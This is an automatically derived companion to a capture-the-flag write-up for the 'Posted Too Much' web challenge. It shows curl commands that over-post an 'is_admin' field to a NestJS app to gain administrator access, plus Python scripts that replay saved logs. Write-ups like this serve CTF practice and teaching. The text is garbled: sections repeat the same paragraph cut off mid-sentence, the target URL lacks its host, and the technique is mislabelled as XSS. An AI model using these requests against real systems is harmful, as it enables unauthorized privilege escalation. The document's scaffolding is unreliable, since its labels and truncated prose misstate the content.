# Posted Too Much — Day 23, Web Exploitation (challenge family web-exploitation-day-13-posted-too-much)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A241A21FA33577C8`
> Repository: MFisher14/2026-Huntress-CTF-Writeups
> Original path: day-23/web-day-13-posted-too-much.md
> Source: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-23/web-day-13-posted-too-much.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Web Exploitation challenge. There is no downloadable artifact: a start returns one or more live target sites in targets[], and the answer for each target is a proof_ token that the target reveals once you exploit it. The targets for our run are long gone (web instances recycle ~25–30 minutes after the last request); everything below is reconstructed from the saved start responses, request logs and verdicts under challenges/day-13/web-exploitation-day-13-posted-too-much/. Our variant's proof tokens and the Game Master's 32-hex flags are deliberately omitted. (The folder lives under challenges/day-13/ because the Web lane numbers its own challenges: this is Web challenge #13, released and played on event Day 23 — the Web lane shipped #11/#12/#13 together that morning, per the Day-23 retro.) All three modes were played as regular (untimed) scored attempts: every saved start and result has d

## Concept

Web Exploitation challenge. There is no downloadable artifact: a start returns one or more live target sites in targets[], and the answer for each target is a proof_ token that the target reveals once you exploit it. The targets for our run are long gone (web instances recycle ~25–30 minutes after the last request); everything below is reconstructed from the saved start responses, request logs and verdicts under challenges/day-13/web-exploitation-day-13-posted-too-much/. Our variant's proof tokens and the Game Master's 32-hex flags are deliberately omitted. (The folder lives under challenges/day-13/ because the Web lane numbers its own challenges: this is Web challenge #13, released and played on event Day 23 — the Web lane shipped #11/#12/#13 together that morning, per the Day-23 retro.) All three modes were played as regular (untimed) scored attempts: every saved start and result has d

## Objective

Reproduce the documented solution for Posted Too Much — Day 23, Web Exploitation (challenge family web-exploitation-day-13-posted-too-much) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. The target app (Target 1 / base)
- 3. The solve path by hand
- 3. The solve path by hand (command 2)
- 3. The solve path by hand (command 3)

## Tools

curl, python, file

## Phases

### analysis: 2. The target app (Target 1 / base)

Recon of the base target, from the shipped prober's saved log (web_l1/proof_hunt-proof-1.json, bodies are stored base64-encoded): So the app (a NestJS "Profile Binder") hands you a clue feed naming two routes. The routes and their suffix hashes (-12990e, -b370ea) are variant-specific — read them from /api/clues, never hard-code them: feature_route (/inspect-12990e) — the write endpoint. GET is 405 post_required, i.e. it wants a POST. secondary_route (/audit-b370ea) — the privileged read. GET is

Documented artifact:
GET /robots.txt        -> 200  (no useful Disallow)
GET /openapi.json      -> 404
GET /api/clues         -> 200  {"framework":"NestJS","feature_route":"/inspect-12990e",
                                 "secondary_route":"/audit-b370ea","current_role":"analyst"}
GET /inspect-12990e    -> 405  {"error":"post_required"}
GET /audit-b370ea      -> 403  {"error":"administrator_required"}

### exploitation: 3. The solve path by hand

A WebClient with a cookie jar is required, because the POST sets your session's privilege and the follow-up GET must reuse that same session. With curl you would keep one cookie file across both requests. Step 1 — read the clue feed to learn the routes. Step 2 — over-post the promotion to feature_route. The form "only asks for your name", so a legitimate body is {"name":"attacker"}. Add the privilege field the server binds but the UI omits. Our run's exploit script (scratch/d23_posted_exploit.py

```bash
TARGET='https://.2026.huntress.ctf.games'
curl -s -c jar.txt -b jar.txt "$TARGET/api/clues"
# -> {"framework":"NestJS","feature_route":"/inspect-12990e",
#     "secondary_route":"/audit-b370ea","current_role":"analyst"}
```

### exploitation: 3. The solve path by hand (command 2)

A WebClient with a cookie jar is required, because the POST sets your session's privilege and the follow-up GET must reuse that same session. With curl you would keep one cookie file across both requests. Step 1 — read the clue feed to learn the routes. Step 2 — over-post the promotion to feature_route. The form "only asks for your name", so a legitimate body is {"name":"attacker"}. Add the privilege field the server binds but the UI omits. Our run's exploit script (scratch/d23_posted_exploit.py

```bash
curl -s -c jar.txt -b jar.txt -X POST "$TARGET/inspect-12990e" \
     -H 'Content-Type: application/json' \
     -d '{"name":"attacker","is_admin":true}'
# -> 201 {"ok":true,...}
```

### exploitation: 3. The solve path by hand (command 3)

A WebClient with a cookie jar is required, because the POST sets your session's privilege and the follow-up GET must reuse that same session. With curl you would keep one cookie file across both requests. Step 1 — read the clue feed to learn the routes. Step 2 — over-post the promotion to feature_route. The form "only asks for your name", so a legitimate body is {"name":"attacker"}. Add the privilege field the server binds but the UI omits. Our run's exploit script (scratch/d23_posted_exploit.py

```bash
curl -s -c jar.txt -b jar.txt "$TARGET/audit-b370ea"
# -> 200 {"ok":true,"effect":"bound_privileged_property","evidence":"proof_"}
```

### analysis: 8. Reproduce offline

The live targets are torn down, so this replays the recon/answer *from the saved evidence* — never contact the hosts. First copy the attempt out of the repo so no tool rewrites it in place: See the base recon the prober did (bodies are base64 in the log): See each Mastery target's class and proof-bearing response (proofs print in the clear from the saved bytes; do not paste them anywhere): Confirm what was submitted and the verdicts (no network). These files hold the real proof_ tokens (in verdi

```bash
cd ~/huntress-ctf
PY=~/huntress-ctf/.venv/bin/python
SRC=challenges/day-13/web-exploitation-day-13-posted-too-much
cp -R "$SRC" /tmp/posted-replay          # work on the copy only
cd /tmp/posted-replay
```

### analysis: 8. Reproduce offline (command 2)

The live targets are torn down, so this replays the recon/answer *from the saved evidence* — never contact the hosts. First copy the attempt out of the repo so no tool rewrites it in place: See the base recon the prober did (bodies are base64 in the log): See each Mastery target's class and proof-bearing response (proofs print in the clear from the saved bytes; do not paste them anywhere): Confirm what was submitted and the verdicts (no network). These files hold the real proof_ tokens (in verdi

```bash
$PY -I -c '
import json,base64
for r in json.load(open("web_l1/proof_hunt-proof-1.json")):
    u=r["url"].split("ctf.games",1)[-1]
    if u in ("/api/clues","/inspect-12990e","/audit-b370ea"):
        b=r.get("body") or ""
        try: b=base64.b64decode(b).decode()
        except Exception: pass
        print(r["method"], r["status"], u, "->", b[:120])
'
```

### analysis: 8. Reproduce offline (command 3)

The live targets are torn down, so this replays the recon/answer *from the saved evidence* — never contact the hosts. First copy the attempt out of the repo so no tool rewrites it in place: See the base recon the prober did (bodies are base64 in the log): See each Mastery target's class and proof-bearing response (proofs print in the clear from the saved bytes; do not paste them anywhere): Confirm what was submitted and the verdicts (no network). These files hold the real proof_ tokens (in verdi

```bash
$PY -I -c '
import json,base64
for f,label in [("mastery/web_l1/proof_hunt-proof-1.json","T1 backup"),
                ("mastery/web_l1/proof_hunt-proof-2.json","T2 idor"),
                ("mastery/web_l1/proof_hunt-proof-3.json","T3 massassign clues")]:
    print("==",label,"==")
    for r in json.load(open(f)):
        u=r["url"].split("ctf.games",1)[-1]
        b=r.get("body") or ""
        try: b=base64.b64decode(b).decode("utf-8","replace")
        except Exception: pass
        if "proof_" in str(b) or u in ("/api/clues","/api/events","/deploy-34924/"):
            print(" ",r["method"],r["status"],u,"->",str(b)[:140].replace(chr(10)," "))
'
```

## Lessons Learned

- The shipped prober can't do over-posting, and that is correct, not a bug. proof_hunt.py is GET-only;
- Field-name guessing cost a little time on the base (a handful of bodies before is_admin). The general
- Don't assume a Mastery bundle is homogeneous. Two of three Mastery targets here were *not* the titled
- Launch the parallel racer at target_ready. The helper on proof-3 arrived after the close and hit
- First thing to check next time: GET /api/clues and GET /robots.txt. Clues name the routes and role;

## Source

- Repository: `MFisher14/2026-Huntress-CTF-Writeups`
- Path: `day-23/web-day-13-posted-too-much.md`
- Commit: `d54cf74a9a537b65648efc7ae6996738cbc10914`
- URL: https://github.com/MFisher14/2026-Huntress-CTF-Writeups/blob/d54cf74a9a537b65648efc7ae6996738cbc10914/day-23/web-day-13-posted-too-much.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
